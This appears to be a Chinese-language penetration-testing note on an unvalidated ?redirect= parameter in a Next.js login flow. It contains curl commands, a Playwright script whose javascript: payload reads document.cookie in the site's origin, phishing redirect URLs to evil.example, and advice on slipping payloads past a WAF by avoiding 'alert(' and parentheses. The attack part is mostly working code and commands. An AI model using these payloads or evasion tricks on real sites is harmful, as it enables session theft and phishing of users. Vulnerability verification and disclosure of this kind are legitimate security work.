# ?redirect= 无校验 → 登录后站外跳转 + javascript: 同源执行

## 指纹 / 定位
- Next.js App Router：响应里 RSC payload 出现 `"searchParams":{"redirect":"..."}`。
- 认证相关路径共用同一回调：`/en-us/signin`、`/en-us/register`、`/en-us/signup`、重置密码页。
- 前端 chunk 关键代码（同写法常见 6 处：邮箱登录/扫码/Google/Apple/Telegram/注册/重置密码后）：
```js
i=(0,u.useSearchParams)().get("redirect")
window.location.href = i ? decodeURIComponent(i) : "/"
```
- `grep -c isLocalURL` 在打包产物中为 0 → 没有 Next.js 官方的站内 URL 校验。

## 判据 1：服务端原样下发、无过滤
```bash
curl -sk --noproxy '*' -D- "https://<host>/en-us/signin?redirect=javascript%3Awindow.__p%3D1" \
  | grep -o '"searchParams":{[^}]*}'
# 期望 200，且回显 "searchParams":{"redirect":"javascript:window.__p=1"}
# 同时无 Location 头 → 证明不是服务端 302 开放重定向
```

## 判据 2：javascript: 在站点源内执行 + 可读 cookie
```python
# pip install playwright && playwright install chromium
import urllib.parse
from playwright.sync_api import sync_playwright

BASE = "https://<host>/en-us/signin"
PAY  = "javascript:void(window.__p=location.origin+'|'+document.cookie)"
with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page()
    pg.goto(BASE + "?redirect=" + urllib.parse.quote(PAY, safe=""),
            wait_until="domcontentloaded")
    expr = "decodeURIComponent(new URLSearchParams(location.search).get('redirect'))"
    print("decoded =", pg.evaluate(expr))
    pg.evaluate("i=>{window.location.href=i}", pg.evaluate(expr))
    pg.wait_for_timeout(800)
    print("pwn =", pg.evaluate("window.__p"))     # 期望 "<origin>|<cookie 串>"
    b.close()
```

## 判据 3：站外跳转（真实登录后）
```
/en-us/signin?redirect=https%3A%2F%2Fevil.example%2Flogin
```
受害者完成一次成功登录后，浏览器被导航到 evil.example（钓鱼页可回填真实品牌 UI）。

## 判据 4：注册链路透传
```bash
curl -sk --noproxy '*' -D- "https://<host>/en-us/register?redirect=https%3A%2F%2Fevil.example%2Fzz"
# 期望 301 → /signup?redirect=...（多跳后参数进入登录链接与 RSC）
```

## 前置与限制
- 受害者必须真实完成一次登录/注册/重置密码后的自动登录（纯访问 URL 只证明注入点存在）。
- 站点无 CSP（响应头无 CSP）→ javascript: 可执行。
- token 由前端 JS 写入 cookie/localStorage（非 HttpOnly）→ JS 可读；若 token 为 HttpOnly，影响降级为纯开放重定向 + 同源 XSS 可用性。
- WAF 只做 token 匹配（alert(、<script>、裸 javascript:alert(...) 被 405），用 `void(window.x=...)` 形态可过。

## 失败常见原因
1. 只 curl 看到 200 就下结论：必须验证客户端赋值路径（RSC 值 ≠ 执行）。
2. 报成「服务端开放重定向」：本类无 Location、无 3xx；随机路径对照（/zzq-path-7788 → 307 /en-us/zzq-path-7788）说明路由兜底存在但重定向在客户端。
3. 载荷被 WAF 拦（405 / 2657B / data-spm=a3c0e）就放弃：换无括号、无 alert 的 payload。
4. 用未登录的浏览器会话测试跳转：未登录不会触发成功回调，必须走完认证。